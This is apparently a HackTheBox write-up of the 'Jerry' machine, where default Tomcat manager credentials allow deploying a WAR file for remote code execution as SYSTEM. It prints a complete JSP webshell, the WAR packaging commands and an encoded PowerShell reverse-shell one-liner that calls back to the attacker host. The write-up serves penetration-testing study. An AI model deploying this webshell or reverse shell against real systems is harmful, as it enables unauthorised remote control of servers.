---
title: HTB - Jerry
date: 2026-12-20
tags:
  - tomcat
  - war-deploy
  - jsp-webshell
  - default-credentials
  - rce
categories:
  - HackTheBox
os: Windows
difficulty: Easy
description: "HTB Jerry (Easy). One port, an Apache Tomcat 7 with the manager app exposed. Default creds tomcat:s3cret get me in, I deploy a WAR with a JSP webshell for RCE, upgrade to a reverse shell, and since Tomcat runs as SYSTEM both flags are right there on the Administrator desktop. One of the shortest boxes on HTB."
---

<p style="text-align:center">
  <img src="featured.png" alt="Jerry box" width="250">
</p>

> **TL;DR** - A single port running Apache Tomcat 7.0.88 with the manager app reachable. The default creds `tomcat:s3cret` log me straight in, and Tomcat's manager lets you upload a WAR file that gets auto-deployed, so I pack a JSP webshell into one, deploy it, and get RCE. I upgrade that to a reverse shell, and because the Tomcat service runs as `NT AUTHORITY\SYSTEM` there's no privesc at all, both flags are sitting on the Administrator desktop. Quick one.

## Recon

Started with a full nmap scan on the host.

```bash
nmap -sV -sC -p- 10.129.136.9 -oN nmap/jerry -Pn
```

![](Images/Jerry-nmap.png)

Just one port open, and it's an Apache Tomcat server, version 7.0.88. So let's look at the webpage, which just shows the default Tomcat landing page.

![](Images/Jerry-webpage.png)

## Foothold (Tomcat manager -> WAR webshell)

Tomcat ships with a manager app at `/manager/` that lets you deploy web apps, so I went to `http://10.129.136.9:8080/manager/` and tried the classic default creds `tomcat:s3cret`, and I was in.

![](Images/Jerry-managerlog.png)

The manager lets you upload a WAR file (that's just a zipped-up Java web app), and Tomcat happily deploys whatever you give it. So the plan is simple: pack a JSP webshell into a WAR, deploy it, and run commands. First the webshell.

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if(cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    OutputStream os = p.getOutputStream();
    InputStream in = p.getInputStream();
    DataInputStream dis = new DataInputStream(in);
    String disr = dis.readLine();
    while ( disr != null ) {
        out.println(disr);
        disr = dis.readLine();
    }
}
%>
```

Then package it as a WAR.

```bash
mkdir -p WEB-INF
jar -cvf shell.war shell.jsp WEB-INF
```

Uploading `shell.war` on the manager GUI.

![](Images/Jerry-managedeplpy.png)

Hitting deploy drops our app, and browsing to `http://10.129.136.9:8080/shell/shell.jsp?cmd=whoami` confirms it works.

![](Images/Jerry-rce.png)

## Shell and both flags

We have RCE, so let's upgrade to a proper reverse shell. I grabbed a PowerShell base64 one-liner from [revshells.com](https://www.revshells.com/) and ran it through the `cmd` parameter.

```ps
powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA2AC4AMgA0ACIALAA0ADQANAA0ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==
```

With a listener on port 4444, I caught the shell.

![](Images/Jerry-shell.png)

Here's the best part: the Tomcat service runs as `NT AUTHORITY\SYSTEM`, so the shell I just caught is already the highest privilege on the box. No privesc needed. Both flags are sitting together on the Administrator desktop, in a file literally called `2 for the price of 1.txt`.

![](Images/Jerry-flags.png)

```
user: 7004dbcef0f854e0fb401875f26ebd00
root: 04a8b36e1545a455393d067e772fe90e
```

## Kill chain summary

| Phase | Vector | Result |
|---|---|---|
| Recon | Tomcat 7.0.88 manager on :8080 | exposed deploy panel |
| Foothold | default creds `tomcat:s3cret` | Tomcat manager access |
| RCE | deploy a WAR with a JSP webshell | command execution as SYSTEM |
| Root | Tomcat runs as SYSTEM | both flags (user + root) |

## Final thoughts

Can't get much shorter than this. Jerry is basically a one-trick box: default Tomcat manager creds and a WAR upload, which is a real-world misconfiguration you still see on internal networks all the time. The cherry on top is that Tomcat was running as SYSTEM, so the foothold and the privesc are the same step, hence the `2 for the price of 1.txt`. Good quick win and a nice reminder to always try default creds on a manager panel.
